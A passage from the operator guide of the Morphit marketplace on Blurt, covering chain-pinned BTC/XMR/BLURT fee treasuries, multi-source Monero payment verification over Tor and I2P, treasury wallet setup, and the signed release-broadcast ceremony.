  in 10 locales, expandable on the post-order page.

### 40.3 What ships on the operator's box (later+)

For the canonical morphit.io operator:

- **Public**: BTC address, XMR address, fee amounts.
  These go on chain via `morphit_release_v1`'s
  `treasury` block.
- **Operator-private**: nothing XMR-specific anymore.
  The `MORPHIT_INDEXER_XMR_FEE_VIEWKEY`
  env var was removed entirely.  No view
  key lives on any operator's box.

For community operators:

- **Public**: nothing — they inherit canonical's
  chain-pinned XMR address automatically.
- **Operator-private**: nothing.  XMR verification works
  out of the box on every Morphit instance with no
  shared secret.

### 40.3a The BLURT fee base is chain-pinned too, and auto-tracked

Until a later fix the BTC/XMR fee **amounts** were chain-pinned but the
**BLURT** fee base was a per-operator env var
(`MORPHIT_INDEXER_FEE_BASE_BLURT`) — a per-node BLURT floor that
could fork the orderbook.  A later change closes that: the `treasury` block
now also carries `blurt: { base }`, resolved chain-pin → env exactly
like BTC/XMR, so **every federated indexer enforces the same BLURT
floor**.  Community operators do NOTHING — you inherit the
chain-pinned base; `MORPHIT_INDEXER_FEE_BASE_BLURT` is now just your
Plan-B fallback / local override (used only on a fresh node, or to
deliberately run a different local floor).

**Auto-re-pin (maintainer-only).**  The enforced amount stays a
fixed chain-pin (no price read in the verifier → no fork, no
quote→pay race); the *displayed* fee tracks the live canonical USD
target (~12.5¢ BLURT, ~25¢ BTC/XMR).  As the market drifts the pin
goes stale, so `ops/systemd/morphit-treasury-repin.timer` (config:
`ops/env/treasury-repin.env.example`) runs a daily drift check and
re-pins only past a 10% threshold that sits **inside** the
verifier's 15% band (quotes are never rejected mid-drift).  The
DEFAULT is **detect-only** (no key): it emits a `treasury_repin_due`
alert and you broadcast by hand — `release-build-payload.ts` (now
prompts for a BLURT fee base) into the laptop-only, key-gated
`release-broadcast.ts` (the **Plan B**, no key online).  Opt-in
auto-broadcast (`MORPHIT_REPIN_ENABLE_AUTO_BROADCAST=1` + a `0600`
key file) builds+signs+broadcasts unattended — **trusted signing
box ONLY, never the production server** (the posting key can re-pin
the treasury).  Failsafes: a price is used only where two of
CoinGecko, CoinPaprika and Kraken agree within 5% (otherwise that
asset is skipped); no proposal ever exceeds 1,000,000 sats, 1 XMR or
100,000 BLURT; an existing pin moves by at most ×2 or ÷2 per run; one
bad feed never blocks a healthy asset; and a fetch failure aborts
with no re-pin. The broadcaster signs the transaction once.  A re-broadcast keeps the same
version (no spurious update banner), updating only the amounts.

### 40.4 Choosing your XMR explorer backend

The XMR fee verifier asks one or more Monero sources about each
payment — onion ones over Tor first, clearnet ones over HTTPS only as
the fallback (§40.4a): a txprove explorer gets `(txid, address, tx key)`
at its `/api/outputs?txprove=1` endpoint; a raw-tx explorer or a node gets
only the txid (the kinds below).  You choose how many sources to ask, and
which.

**The default ships with nine (v1.21.15): two onion explorers and one I2P
explorer, then the clearnet six — three explorers + three public Monero
nodes.**  How strong the cross-check
actually is depends on `MORPHIT_INDEXER_XMR_MIN_SUCCESSFUL_RESPONSES`
— the number of explorers that must AGREE on the proven amount
before a result is accepted.  **Since v1.20.0 its default is
`2`** (when unset, and when at least two explorers are configured),
so a single compromised or coerced explorer cannot decide a
verification on its own.  If your own explorer list has only one
entry, the quorum drops to `1` and the indexer says so at boot.
A higher setting asks for more agreeing sources (`3` = any three of them; the
hidden tier — two onion explorers and one I2P — can then just meet it on its own).  At `1` you get
availability, not agreement-based defense.

```bash
MORPHIT_INDEXER_XMR_EXPLORER_URLS=http://xmrexplrthytnunr4jasr3vnjc6jo5idsyxzv74a7ep7dy7lwcv2eoyd.onion,http://nklwsomtuok6dhqqecp3a26xzgokfgmeuaplcdkaxehncg57yzarvbad.onion,https://xmrchain.net,https://moneroexplorer.org,raw-tx+https://moneroblocks.info,node+https://xmr-node.cakewallet.com:18081,node+https://node.monero.fail,node+https://xmr.cryptostorm.is
```

**When the sources do not agree, or only one answers (v1.20.2).** All sources of a
tier (§40.4a) are asked, fastest first; the first two that agree decide. A source that is
down only goes to the pool's cooldown. A payment no two sources can confirm waits
(`pending_external`) and is re-checked every 30 minutes — but once the order has
waited **two hours**, if exactly ONE source can be reached and every other one was
simply unreachable (none said "not found", none answered differently), that one
answer is accepted when the payment is at least **10 blocks** deep (log
`xmr_fee_accepted_on_one_explorer`) — on a node that may use clearnet, only once
ALL its sources (onion and clearnet) have been asked. Sources that disagree are never settled by one
of them: the order waits for more sources and the journal says
`xmr_explorers_disagree` with what each one answered.

**Upgrades keep the list current (v1.20.2; onion sources v1.21.0).** `morphit-ops
init` wrote the list of its day into `/opt/morphit/morphit.env`, and nodes set up
before v1.20.0 still listed three dead explorers and none of the newer sources. The
upgrade's "Monero fee-source heal" removes the retired explorers below and adds each
current default ONCE — since v1.21.0 that includes the two onion explorers, since
v1.21.15 xmr.mx's I2P explorer
(remembered in `/var/lib/morphit/fee-explorer-defaults.json`, so a default you remove
afterwards stays removed); your own explorers stay where they are, and a list you set
EMPTY (XMR fees off) is left empty. The "Bitcoin fee-source heal" does the same for
`MORPHIT_INDEXER_BTC_EXPLORER_URLS` (adds the onion explorers to the wizard's
two clearnet ones; since v1.21.15 also mempool.foundation.xyz's onion and runbtc's
I2P mempool). A node installed by Ansible never sets either key and simply
takes the current default.

The list holds three kinds of source.

- **`https://…` or `http://<onion>` (txprove):** an explorer running the
  `moneroexamples/onion-monero-blockchain-explorer` code. The indexer asks it to
  prove the payment: `/api/outputs?txhash=…&address=…&viewkey=…&txprove=1`
  returning JSON with `status: "success"` and `data.outputs[*]: {amount, match}`,
  and, for order-bound fees (§40.13), `/api/transaction/<txid>` returning
  `data.payment_id8` and `data.extra`. The payment's tx key is sent to it.
- **`raw-tx+https://…` (raw transaction):** an explorer with moneroblocks.info's API
  (`/api/get_transaction_data/<txid>`, `/api/get_block_data/<height>`,
  `/api/get_stats`). The indexer fetches only the raw transaction and checks the
  payment itself: it hashes the served transaction and requires the txid (so the
  explorer cannot serve a made-up one), finds the output(s) paying the fee address
  with the tx key, decodes the amount, and checks it against the output's amount
  commitment. **The tx key never leaves the indexer.** Confirmations come from the
  block the explorer's transaction page links to, checked against that block's JSON
  (the block must list the txid). Only current (RingCT type 6, 2022+) transactions
  are accepted this way.

- **`node+https://…` (public Monero node, v1.20.2):** a `monerod` restricted RPC (a
  public "remote node"). The indexer POSTs `/get_transactions` with
  `decode_as_json` and checks the returned transaction exactly like a raw-tx
  explorer's — same hash, outputs and commitments; `confirmations` comes from the
  node. A pruned node's copy has no signatures but carries `prunable_hash`, which is
  enough for the txid check. **Only the txid is sent** (already public in the order
  op). HTTPS (or an onion, which Tor encrypts end to end), so the depth it reports
  cannot be altered on the way.

A raw-tx or node answer counts as one independent source in the
`MORPHIT_INDEXER_XMR_MIN_SUCCESSFUL_RESPONSES` quorum, exactly like a txprove answer.

> **Monero note — that `viewkey=` parameter does NOT carry a real
> view key.** It is the `onion-monero-blockchain-explorer`'s own
> API naming. Combined with `txprove=1`, the explorer interprets
> the value as the payment's transaction private key (the 64-hex
> key the payer's wallet shows, e.g. `get_tx_key <txid>`),
> NOT a wallet view key. Morphit never holds, transmits, or logs
> a treasury view key — there isn't one (see §12 and §40.2). The
> indexer puts the payer's per-payment tx key (also in the public
> order op) in that slot; see §40.13 for what it reveals. (The
> indexer logs only the explorer's base URL, never the full URL
> with the key.)

**Default sources (onion explorers checked over Tor 2026-10-02, clearnet explorers
2026-09-28, nodes 2026-10-01):**
- `http://xmrexplrthytnunr4jasr3vnjc6jo5idsyxzv74a7ep7dy7lwcv2eoyd.onion` — txprove
  (xmrblocks, run by runbtc)
- `http://nklwsomtuok6dhqqecp3a26xzgokfgmeuaplcdkaxehncg57yzarvbad.onion` — txprove
  (xmrblocks, run by suddenwhipvapor)
- `https://xmrchain.net` — txprove (reference instance, run by moneroexamples)
- `https://moneroexplorer.org` — txprove
- `raw-tx+https://moneroblocks.info` — raw transaction (no txprove)
- `node+https://xmr-node.cakewallet.com:18081` — public node (Cake Wallet)
- `node+https://node.monero.fail` — public node (monero.fail)
- `node+https://xmr.cryptostorm.is` — public node (cryptostorm)

(Each onion explorer answered `/api/networkinfo` over Tor on 2026-10-02 — the same
software as xmrchain.net, JSON API on. Each node answered `/get_height` at the chain
tip with `untrusted: false` on 2026-10-01. `morphit-ops init` probes every clearnet
source the same way before using it; it does not probe an onion one — that would
hand its name to the box's resolver — the indexer probes those over Tor.)

**Dropped from the default (2026-09-28):**
- `https://localmonero.co/blocks` — now redirects to moneroblocks.info (listed above
  as a raw-tx explorer)
- `https://monerohash.com/explorer` — the explorer page is up but its JSON API
  (`/explorer/api/…`) returns 404
- `https://exploremonero.com` — a JavaScript page with no JSON API

An upgrade to v1.20.2 or later removes them from the env file by itself (see above).

**Explorers known to be NOT API-compatible:**
- `https://xmrscan.org` — different codebase
- `https://blockchair.com/monero` — different API
  shape, no `txprove=1` endpoint
- `https://monero.bar` — lightweight network-health
  dashboard (block height, difficulty, hashrate, pool
  distribution, RPC node status); useful for operators
  eyeballing the state of the Monero network and for
  spot-checking RPC node availability, but **not** a
  full block explorer and does NOT expose the
  `/api/outputs?txprove=1` endpoint.  Do not add to
  `MORPHIT_INDEXER_XMR_EXPLORER_URLS`.  Bookmark it as
  a sidebar tool, not a verification source.

**Option 1: Public multi-explorer (default).**  No
operator setup.  The two onion explorers (over Tor) and the I2P one (through
i2pd) answer first, and two must agree; the clearnet sources are the fallback.  The txprove
explorers see the per-payment data (txid, address, tx key) — an onion
one never sees your node's address; moneroblocks.info and the nodes
see only the txid.  None of them accumulates any wallet-level secret
(the tx key is single-payment).  This is the recommended default for
new operators: leave `MORPHIT_INDEXER_XMR_EXPLORER_URLS` unset.

**Option 2: Self-hosted Monero block explorer + local
monerod (priority #2 maximum independence).**  Spin up
your own monerod and `monero-block-explorer` on the
operator box; point the verifier at localhost.  No
third-party sees any verification request.

```yaml
# In docker-compose.yml on your operator box:
# (Pin both images to specific tags — never `:latest` — for
#  reproducibility.  Update by checking the upstream pages for
#  current stable releases before each deploy.)
services:
  monerod:
    # Check https://github.com/sethforprivacy/simple-monerod-docker/pkgs/container/simple-monerod
    # for the current Monero stable release; pin to that tag.
    image: ghcr.io/sethforprivacy/simple-monerod:v0.18.4.1
    volumes:
      - ./monero-data:/home/monero/.bitmonero
    command:
      - --restricted-rpc
      - --rpc-bind-ip=0.0.0.0
      - --rpc-bind-port=18081
      - --confirm-external-bind
      - --no-igd
      - --enable-dns-blocklist
    networks: [internal]

  block-explorer:
    # Locally-built image (the `build:` directive below compiles
    # from source).  Pin the local tag so `docker compose up`
    # rebuilds deterministically when the upstream changes.
    image: morphit-xmrblocks:v1
    build:
      context: https://github.com/moneroexamples/onion-monero-blockchain-explorer.git
    depends_on: [monerod]
    command: >
      ./xmrblocks
        --daemon-url=monerod:18081
        --enable-json-api
        --enable-ssl
    ports:
      - "127.0.0.1:8081:8081"
    networks: [internal]

networks:
  internal:
    driver: bridge
```

Then in `/etc/morphit/indexer.env`:

```bash
MORPHIT_INDEXER_XMR_EXPLORER_URLS=https://localhost:8081
```

(Use HTTPS via a local reverse proxy with a self-signed
cert, or publish the explorer as your own Tor onion
service and list it as `http://<your onion>`: plain
`http://` is accepted for `.onion` / `.i2p` hosts only.)

What this option costs: ~50 GB disk for the Monero
chain, sync time ~3-7 days, and ongoing block ingestion
(low CPU, but persistent).  For high-volume operators
who care about priority #2 maximum independence, this
is the right answer.

**Option 3: Hybrid (recommended for security-conscious
operators).**  Multiple explorer URLs combining
self-hosted + public.  Detect manipulation: if your
self-hosted result ever disagrees with the public ones,
you have evidence.

```bash
MORPHIT_INDEXER_XMR_EXPLORER_URLS=https://localhost:8081,https://xmrchain.net,raw-tx+https://moneroblocks.info
```

**How disagreement is handled.**  The verifier groups the
responding explorers by the amount each one proves and takes the
**largest agreeing group** ("bucket").  It accepts that bucket's
amount once the bucket has at least
`MORPHIT_INDEXER_XMR_MIN_SUCCESSFUL_RESPONSES` members (default
`2` since v1.20.0); a minority reporting a different amount is simply outvoted,
not treated as a hard error.  Non-responding explorers (timeout,
network error, circuit-breaker open) are skipped — they don't
block the verification, and the breaker handles per-explorer
flakiness.  If no amount gathers enough agreeing explorers, the
verifier returns `pending_external` with reason `quorum not met:
best group had < N agreeing explorers (…)` (or `all N explorers in
cooldown` when every explorer is in cooldown), and the re-check
asks again later.  Raising the quorum above 1 is what keeps a
minority outlier from deciding — a compromised explorer, a chain
reorg, or a stale view at one explorer.

**Failure modes by config size.**

- 1 explorer: any outage stops XMR verification (orders
  wait in `pending_external`).  Any compromise lies
  undetected.
- 2 explorers: outages tolerated by either; lies
  detectable as long as both don't lie identically.
- The default (two onion explorers and one I2P explorer, then six
  clearnet sources): high availability + cross-check.  With the quorum
  at `2`, two would need to be compromised collude-style to
  lie undetected.
- Several explorers including self-hosted: as above PLUS
  the self-hosted result is authoritative-to-you;
  divergence is evidence rather than a coin-flip.

**These detection properties hold with
`MORPHIT_INDEXER_XMR_MIN_SUCCESSFUL_RESPONSES` ≥2 — the default
since v1.20.0.** Only if you set it to `1` (or configure a single
explorer) is the largest single response trusted, so that a lie
from a lone responding explorer is NOT detected.

### 40.4a Onion first: how a node reaches the fee explorers (v1.21.0)

Every node asks the BTC and XMR fee explorers as **Tor onion services first**,
and a zero-clearnet node asks nothing else: verifying fees needs no third-party
clearnet service. The default lists live in ONE place,
`packages/operator-config/src/feeSources.ts`, and apply whenever the env key is
unset (each onion one answered over Tor when the maintainer checked on
2026-10-02; mempool.foundation.xyz's on 2026-10-23). Since v1.21.15 the lists
also carry I2P explorers, asked through i2pd with the onion ones (both are
"hidden" sources: asked first, kept on a zero-clearnet node):

- **BTC** (`MORPHIT_INDEXER_BTC_EXPLORER_URLS`, 8 by default): five onion Esplora
  explorers — mempool.space's official onion, mempool emzy, mempool runbtc,
  Blockstream Esplora, mempool.foundation.xyz — and runbtc's I2P mempool, then
  `https://blockstream.info/api` and `https://mempool.space/api`.
- **XMR** (`MORPHIT_INDEXER_XMR_EXPLORER_URLS`, 9 by default): two onion xmrblocks
  explorers (runbtc, suddenwhipvapor) and xmr.mx's I2P explorer, then the six
  clearnet sources of §40.4.
- **Prices** (`MORPHIT_INDEXER_PRICENODE_URLS`, 5 by default): the Haveno and Bisq
  pricenodes, §13.

Left out of the defaults: services that did not answer at all (mempool
devinbileck; xmrblocks moneroexamples, emzy and devinbileck; Cake Wallet's
mempool onion timed out on 2026-10-23), services that answered only with a web
page, so their JSON API is not shown to be on (Blockchair, P2Pool.io's
explorer), xmr.mx's onion (its API sits behind a captcha a server cannot pass),
the P2Pool observers (not block explorers) and the Monero stagenet / testnet
explorers. A source that answers with a page instead of its JSON API (a captcha,
an error page) counts as a malformed answer, not as "no such payment". Only an
explicit "not found" means that, and only from as many sources as the quorum:
an Esplora explorer's own `Transaction not found` (or mempool's `No such
mempool or blockchain transaction`), a Monero explorer's JSON error, or a
Monero node's missed-transaction list. A bare HTTP 404 is not one (v1.21.15).

**How a request travels.** Through the indexer's own Tor SOCKS port
(`MORPHIT_INDEXER_TOR_SOCKS`), on a **fresh circuit per request** (random SOCKS
credentials — Tor's `IsolateSOCKSAuth`, on by default), so two lookups — two
payers' fees — never share a circuit. The onion name is resolved inside Tor,
never by the box's resolver, and the service never sees your node's address. An
onion entry is written `http://…onion`: the address is the service's key and Tor
encrypts end to end; the config accepts plain `http://` only for `.onion` /
`.i2p` hosts, `https://` everywhere else. No redirect is followed; an answer is
capped (2 MiB from an explorer, 512 KB from a pricenode) and its shape checked.
Onion services are slow — 2 to 40 s per answer when measured — so the SOCKS
exchange may take 45 s and a request 60 s.

**In which order.** First the explorers that need no clearnet (onion, I2P, or an
explorer on this box); they must reach the usual quorum among themselves
(`MORPHIT_INDEXER_{BTC,XMR}_MIN_SUCCESSFUL_RESPONSES`, default 2). Their verdict
— paid, not paid yet, underpaid, no such transaction — is final. Only when they
give no answer does a node that may use clearnet ask **all** its explorers, onion
and clearnet, with the same quorum (and only then may the XMR one-source rule of
§40.4 apply). The first tier is used only when it holds enough explorer
operators (below) to meet the quorum on its own.

**One operator, one vote.** The quorum counts explorer *operators*, not URLs: one
operator's onion, I2P and clearnet addresses (runbtc's onion and I2P explorers,
mempool.space's or Blockstream's onion and clearnet sites) give one answer, the
second address being only a fallback when the first cannot be reached. The
default hidden explorers carry their operator's name in
`packages/operator-config/src/feeSources.ts` (`EXPLORER_OPERATORS`); any other
hidden service counts on its own, and a clearnet host by its last two labels
(`node.monero.fail` and `xmr.monero.fail` are one). The defaults are five BTC and
nine XMR operators. The quorum itself is set from the operators in your list: left
unset, it is two, or one when your list names only one operator (said at boot, as
for a one-explorer list); an explicit `*_MIN_SUCCESSFUL_RESPONSES` above the number
of operators refuses to boot. A tier with fewer operators than the quorum is not
asked on its own (the full list is). It never passes on one operator's word unless
your list has only that one.

**A zero-clearnet node** (no clearnet RPC) drops the clearnet entries of its lists
— never contacted, no DNS question — and verifies through the onion explorers
alone. It **offers** BTC and XMR (its treasury address on `/v1/instance`; the
client hides a method whose address is null) only while at least one onion
explorer of that method answers: the indexer probes each one in the background
every 10 minutes (BTC `/blocks/tip/height`; XMR `/api/networkinfo`, mainnet only),
and one answer counts for 30 minutes. Right after a start nothing is offered until
the first answer. A list with no onion, I2P or local entry turns the method off on
such a node (`btc_fee_off` / `xmr_fee_off` with `reason=no_hidden_explorers` in the
journal).

**Never inside a request.** Fees are verified by the background re-check (new
orders every 30 s, all of them every 10 minutes), which the indexing loop starts
and does not wait for. "I've paid — check now" (`POST
/v1/orders/:account/:permlink/check-fee`) starts one look and answers at once
(`queued: true`); the pay panel shows the result on its next refresh.

**Your own onion explorer.** Run an Esplora or xmrblocks instance as a Tor onion
service and list it as `http://<your onion>`; it joins the first tier.

### 40.5 Generating the keys (one-time, before first broadcast)

You need:

- A dedicated **Bitcoin address** for treasury inflows.
- A dedicated **Monero address** for treasury inflows.
- A way to **broadcast a signed `custom_json` op from
  `@morphit`** — typically a Blurt-aware wallet (Vessel,
  blurt-cli, beempy, dblurt-script).

**Bitcoin address.**  Create a fresh wallet for treasury
inflows.  Native segwit (`bc1q...`) is recommended for
the lower miner fees.  Whatever Bitcoin wallet you use
is fine; just make sure the seed is backed up offline
and the spending key never reaches the morphit.io
production server.

**Monero address.**  Create a fresh wallet for treasury
inflows:

```
$ monero-wallet-cli --generate-new-wallet=morphit-treasury.wallet \
                    --restore-height=<recent-block> \
                    --mnemonic-language=English

# Inside the prompt:
[wallet]: address                # → primary address (95 chars, starts with `4`)
[wallet]: spendkey               # NEVER publish this — it lets anyone spend your funds.
[wallet]: seed                   # Back up the 25-word seed offline.
```

**Note (later+):** you do NOT need to extract or
record the wallet's private view key.  Earlier parts of
this guide (105/106/107) instructed operators to put the
view key in env; that's no longer required.  XMR
verification uses per-payment proofs from users'
wallets, which are checked against the public address
alone.

**Note: the previous `verify-xmr-viewkey.ts`
diagnostic-only helper script was retired.**
Wallet creation can be sanity-checked end-to-end with the
modern flow: configure `MORPHIT_INDEXER_XMR_FEE_ADDRESS`,
restart the indexer, send a small test payment and run the
§40.13 self-test on it (`xmr-fee-selftest.ts --unbound`, on
the laptop), or have a trusted contact post a real order with
the payment's tx key (`get_tx_key <txid>`) through the Morphit
UI. If it verifies, your XMR configuration is correct.

### 40.6 Broadcasting the release op

Once your keys are ready, build a `morphit_release_v1`
payload carrying the `treasury` block.  Full shape
(later+ — no viewkey field):

```json
{
    "version": "1.0.0",
    "hash_manifest": {
        "/index.html": "sha256-...",
        "/_app/...": "sha256-..."
    },
    "endpoints": {
        "blurt_rpc": [
            "https://rpc.blurt.blog",
            "https://rpc.beblurt.com"
        ]
    },
    "signature": "(optional)",
    "treasury": {
        "btc": {
            "address": "bc1q...",
            "satoshis": 416
        },
        "xmr": {
            "address": "4...",
            "piconero": "781250000"
        }
    }
}
```

A helper script generates this for you.  Note the
`hash_manifest` is NOT hand-typed — you derive it from the
published release tarball's prebuilt `apps/web/build` with
`apps/web/scripts/verify-json-to-release-manifest.mjs` (step 0
below), never a laptop build; you give the builder its path.
See the numbered flow below for the exact commands.

The script:

- Takes the version, manifest-file path, and endpoints
  (via prompts on a TTY, or the `MORPHIT_BUILD_*` env vars)
- Pre-fills the BTC/XMR treasury from the canonical
  addresses baked into `canonicalTreasury.ts`
- Validates against the same rules the indexer enforces
- Refuses to emit any payload containing a 64-hex
  string (defense against accidentally including a view
  key — the invariant carried forward into
  108++)
- Does NOT prompt for the view key

Sign + broadcast as a `custom_json` op:

```javascript
{
    required_auths: [],
    required_posting_auths: ["morphit"],
    id: "morphit_release_v1",
    json: "<the JSON string you just built>"
}
```

Sign with the `@morphit` **private** posting key (the WIF, starts "5…" — NOT the public posting key).  This key lives
**off** the morphit.io production server, on a personal
machine you trust — typically your laptop.

You do NOT need to hand-assemble that op or find a wallet
that broadcasts arbitrary `custom_json`.  The repo ships a
helper that does it from the same machine, using the same
Blurt library the relay uses (`@beblurt/dblurt`):

The release ceremony prints these commands filled in for the version
(`bash scripts/eli5-release.sh <version>`, Blocks 3 and 4); in short, from the
repo root on the laptop:

```
# first) install exactly this release's packages, running no install script.
#    Unpacking the release tarball over your repo updates the code but NOT
#    node_modules, and the scripts below then import whatever old copies are
#    still installed (v1.20.0: the payload builder died on an outdated
#    @noble/curves):
npm ci --ignore-scripts --no-audit --no-fund
# clear values an earlier ceremony left in this terminal (the payload builder refuses them):
unset $(env | grep -o '^MORPHIT_BUILD_[A-Z0-9_]*')

# 0) fetch the anchor and the tarball release.yml published, and derive the
#    SRI hash manifest from the tarball's prebuilt apps/web/build — NOT a
#    laptop build (a plain laptop build, without the release's
#    SOURCE_DATE_EPOCH, is not byte-identical, so a laptop-built manifest
#    trips the frontend's "Build integrity check failed" banner; the
#    release check below rebuilds WITH it, only to compare). The tarball is checked against the
#    anchored SHA-256, and its files against the verify.json inside it. Only
#    the tamper-critical BOOTSTRAP subset goes on chain (shell + service
#    worker + entry loader — under the indexer's 4 KB per-field JSONB cap;
#    /verify.json keeps the full per-file coverage):
curl -fsSL https://git.agorise.net/agorise/morphit/releases/download/v<semver>/distribution-anchor.env -o /tmp/morphit-anchor.env
curl -fsSL https://git.agorise.net/agorise/morphit/releases/download/v<semver>/morphit-v<semver>.tar.gz -o /tmp/morphit-v<semver>.tar.gz
node apps/web/scripts/verify-json-to-release-manifest.mjs --anchor /tmp/morphit-anchor.env \
  --tarball /tmp/morphit-v<semver>.tar.gz > /tmp/morphit-build-manifest.json
# the tarball must be exactly the signed tag, plus the website built from it
# (the website is rebuilt from the tag and compared; stop if it says otherwise):
node scripts/verify-release-build.mjs --tag v<semver> --tarball /tmp/morphit-v<semver>.tar.gz

# 1) build the payload — BTC/XMR treasury pre-filled from
#    apps/indexer/src/config/canonicalTreasury.ts; the anchor file is parsed
#    (never sourced). < /dev/null forces non-interactive mode so the
#    redirected stdout is clean JSON (not echoed prompts):
MORPHIT_BUILD_ANCHOR_FILE=/tmp/morphit-anchor.env MORPHIT_BUILD_VERSION=<semver> \
  MORPHIT_BUILD_BLURT_BASE=125 \
  MORPHIT_BUILD_HASH_MANIFEST_FILE=/tmp/morphit-build-manifest.json \
  ./node_modules/.bin/tsx apps/indexer/scripts/release-build-payload.ts < /dev/null > /tmp/morphit-release.json

# 2) PREVIEW — prints the exact op, asks for NO key, sends nothing:
./node_modules/.bin/tsx apps/indexer/scripts/release-broadcast.ts /tmp/morphit-release.json --dry-run

# 3) sign + broadcast for real (prompts for the PRIVATE posting key / WIF, masked):
./node_modules/.bin/tsx apps/indexer/scripts/release-broadcast.ts /tmp/morphit-release.json
```

**Broadcast BEFORE any instance upgrades, morphit.io included.** Since
v1.21.0, `morphit-ops upgrade` installs a release only with a signature from a
pinned key or by its SHA-256 in this on-chain record. CI holds no signing key,
so until the record exists every upgrade refuses the release ("The release is
not signed, and no signed on-chain release record names its hash"). That is
what stopped the v1.21.1 ceremony, which upgraded morphit.io first. Once
morphit.io has upgraded, the ceremony's Block 6 checks that it serves the
anchored build: the same manifest command with `--served` and the site's
`/verify.json`.

**A change to what the record may contain needs a release in between.**
Because the broadcast comes first, every node, morphit.io included, judges a
new record with the PREVIOUS release's validator (`handlers/release.ts`), and
an op it rejects stays rejected after it upgrades. So a release that widens
what the record may carry (a new field, a new allowed character, a higher
cap) ships the new check first, and only a later release's record uses it.

`release-broadcast.ts` re-validates the payload, refuses any
64-hex secret, reads the posting WIF from a MASKED prompt
(never a file, never an env var, never logged), shows you the
derived public key to eyeball before sending, then broadcasts
across the default RPC nodes.  **LAPTOP ONLY** — never run it
on the production server; that box must never hold the posting
key.

**How the broadcast is sent (v1.20.0)** — the same for
`release-broadcast.ts`, `rpc-directory-`, `chain-snapshot-` and
`indexer-snapshot-broadcast`: the transaction is **signed once** and that
exact transaction is offered to the RPC nodes in health order (they are
checked first, with a spinner: a clearnet node gets up to 5 seconds to
answer, a hidden one up to 20; when hidden nodes are among them, once one
node has answered the others get eight more seconds, and one still silent
then is tried last). It used to be re-signed
per node, so a lost acceptance could put a SECOND op on chain. A node that
answers "duplicate transaction" counts as success (an earlier attempt
landed). If the transaction expires before any node confirms it, the
script stops with the transaction id and asks you to look it up on a
block explorer BEFORE running again — never re-run blindly.

**Which nodes (v1.21.18).** The six clearnet nodes, plus the hidden ones your
laptop can reach: the scripts first look for Tor (`MORPHIT_INDEXER_TOR_SOCKS`,
else `127.0.0.1:9050`, else Tor Browser's `127.0.0.1:9150`; it must answer a
SOCKS5 greeting) and for i2pd (`MORPHIT_INDEXER_I2P_HTTP_PROXY`, else
`127.0.0.1:4444`; it must answer HTTP). The seven `.onion` nodes join when Tor
answers, the seven `.b32.i2p` ones when i2pd does, and the run prints which
(and how to add the rest: `sudo apt install tor` / `i2pd`). All of them are
ranked together and the best goes first. `--no-hidden` keeps to clearnet,
`--include-hidden` asks all fourteen whatever the check found, and `--node
<url>` still pins one node.

### 40.7 For community operators (running your own Morphit instance)

Default behavior:

1. **Leave `MORPHIT_INDEXER_BTC_FEE_ADDRESS` unset**
   (absent, or commented out). Your indexer inherits the
   canonical BTC address (the built-in default, then the chain
   pin). Users on your instance pay BTC fees to the canonical
   Morphit treasury. An explicitly **empty** line
   (`MORPHIT_INDEXER_BTC_FEE_ADDRESS=`) is different: it turns
   BTC fees OFF on your node, even when a release pins an
   address, and `/v1/instance` then shows `treasury.btc: null`.
   `morphit-ops upgrade` comments out such a line once per box,
   with a note.

2. **Leave `MORPHIT_INDEXER_XMR_FEE_ADDRESS` unset** in the same
   way; an explicitly empty line turns XMR fees off. An empty
   explorer list also turns that fee method off. A zero-clearnet
   (Tor + I2P) node takes BTC/XMR fees through the onion explorers
   of the default lists and never contacts their clearnet entries
   (§40.4a).

3. **You still get your 90% operator share on
   BLURT-paid fees** (separate pipeline, see §28).
   Only BTC/XMR fees go 100% to canonical's treasury;
   BLURT fees split 90/10 to you. Other instances show
   your BLURT-paid orders once your fees account is in
   your on-chain registration and your operator account
   is listed in a release (or staked) — including the
   live orders paid before that ("Across instances
   (v1.20.0)" in the fees-account section).

4. **Choose your XMR explorer backend** (§40.4 above).
   The default ships six independent sources: three Monero
   explorers (xmrchain.net and moneroexplorer.org, which prove
   the payment, and moneroblocks.info, whose raw transaction the
   indexer checks itself) and three public Monero nodes.  Two
   of them must agree by default
   (`MORPHIT_INDEXER_XMR_MIN_SUCCESSFUL_RESPONSES`, default `2`
   since v1.20.0), so this cross-check rejects single-source
   manipulation (§40.4).
   Self-host a `monero-block-explorer` Docker container
   against your own `monerod` for maximum independence.

5. **No view key needed, no shared secret needed.**
   Every Morphit instance verifies XMR fees
   independently using user-submitted per-payment
   proofs.  Canonical morphit.io has no privileged
   role in your verification.

**You cannot collect BTC or XMR fees in a wallet of your
own.** Putting your own address in
`MORPHIT_INDEXER_XMR_FEE_ADDRESS` (or
`MORPHIT_INDEXER_BTC_FEE_ADDRESS`) does not do that:

- Your site shows its users only the treasury pinned on
  chain by the signed release (`/v1/release.treasury`) as
  the address to pay, never your setting. Your indexer, like
  every other, also checks BTC/XMR fees against the pinned
  treasury whenever a release pins one
  (`apps/indexer/src/indexer/treasurySource.ts`: the chain
  pin first, your setting only while no release pins an
  address).
- From 1 November 2026 (by block time) your setting is not
  used at all: a BTC or XMR order is accepted only when the
  release in force at the order's block pins its amount —
  and that release pins the treasury address with it — and
  is refused on every node otherwise (`fee_amount_not_pinned_xmr`).
  Once a release pins `primary_address`, an XMR fee must be
  paid to the integrated address made from that pinned
  address for the one order (§40.13), on every node.

So nothing changes for XMR-paid listings on your site: your
users pay the Morphit treasury, every instance checks the
payment the same way and shows the order once it is
verified, and the fee goes 100% to the treasury, like BTC
fees. What you earn is the 90% share of BLURT fees (item 3
above). Your only choice for XMR is on (the default: leave
the line out) or off (an explicitly empty
`MORPHIT_INDEXER_XMR_FEE_ADDRESS=` line). Off, your site
offers no XMR payment; from 1 November an XMR order posted
on another instance is still stored on your node, kept
pending and not shown on your pages (the BTC and XMR bullet
below).

#### The same fee rules on every node, from 1 November 2026 (v1.21.18)

Every indexer stores whether a fee was paid, and every other verdict that
reads it (a trade completed, a review, a featured slot) depends on it. Some
of the inputs were each node's own settings, so two nodes fed the same
blocks could disagree. From **2026-11-01 00:00 UTC, by the block's time**
(not your server's clock), every node uses the same inputs. Orders, fees and
bids in older blocks keep the result every node already recorded.

- **Tolerance:** 0.1% (0.001) on every node.
  `MORPHIT_INDEXER_FEE_TOLERANCE` only counts for older blocks.
- **BLURT listing fee base:** the base pinned by the newest release in a
  block before the listing's block, or 125 BLURT when no release pins one.
  `MORPHIT_INDEXER_FEE_BASE_BLURT` only counts for older blocks.
- **BTC and XMR listing fees:** judged by the amount the release in force
  at the order's block pins (the same release rule), and accepted on every
  node, also on one that does not check that method. With no amount pinned,
